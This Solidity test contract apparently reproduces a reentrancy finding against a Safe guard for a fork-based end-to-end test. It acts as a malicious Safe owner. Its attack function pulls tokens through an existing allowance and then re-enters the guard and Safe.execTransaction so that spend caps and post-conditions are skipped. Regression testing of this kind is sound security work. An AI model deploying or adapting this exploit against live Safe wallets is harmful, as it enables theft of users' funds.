// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/// @title RealSafeReentrantOwner
/// @notice Used by test/fork-e2e.live.test.ts against the REAL Safe singletons on a fork of Base.
///
///         It plays the attacker from the reentrancy finding: a contract that is one of the Safe's owners and already
///         holds a token allowance from the Safe. While the Safe is executing a transaction that calls it, it tries
///         to (1) arm a second attestation and (2) run a NESTED Safe transaction. Safe.execTransaction has no
///         reentrancy guard, so before the fix this reset the guard's per-transaction state and the outer
///         transaction's post-conditions and spend caps were never checked.
///
///         Calldata for both reentrant calls is supplied by the test (`prime`) so this contract needs no knowledge of
///         the Safe or guard ABIs, and works unchanged against Safe 1.3.0 and 1.4.1.
contract RealSafeReentrantOwner {
    address public immutable token;
    address public immutable attacker;

    address public safe;
    address public guard;
    bytes public armCalldata; // guard.armAttestation(...) for the nested transaction
    bytes public nestedCalldata; // safe.execTransaction(...) for the nested transaction

    bool public lastArmOk;
    bool public lastNestedOk;
    bytes4 public lastArmError;
    bytes4 public lastNestedError;
    uint256 public reentryAttempts;

    constructor(address token_, address attacker_) {
        token = token_;
        attacker = attacker_;
    }

    function prime(address safe_, address guard_, bytes calldata arm, bytes calldata nested) external {
        safe = safe_;
        guard = guard_;
        armCalldata = arm;
        nestedCalldata = nested;
    }

    /// @notice Attempts the two reentrant calls without moving funds, and records how each one ended.
    function probe() external {
        _reenter();
    }

    /// @notice Pulls `amount` out of the Safe through the pre-existing allowance, then tries to disarm the guard.
    ///         Errors from the reentrant calls are swallowed so this call itself returns normally.
    function attack(uint256 amount) external {
        // transferFrom(address,address,uint256)
        (bool ok,) = token.call(abi.encodeWithSelector(0x23b872dd, safe, attacker, amount));
        require(ok, "transferFrom failed");
        _reenter();
    }

    function _reenter() private {
        (bool ok, bytes memory ret) = guard.call(armCalldata);
        lastArmOk = ok;
        lastArmError = _selector(ret);
        (ok, ret) = safe.call(nestedCalldata);
        lastNestedOk = ok;
        lastNestedError = _selector(ret);
        reentryAttempts++;
    }

    function _selector(bytes memory ret) private pure returns (bytes4 sel) {
        if (ret.length >= 4) {
            assembly {
                sel := mload(add(ret, 32))
            }
        }
    }
}
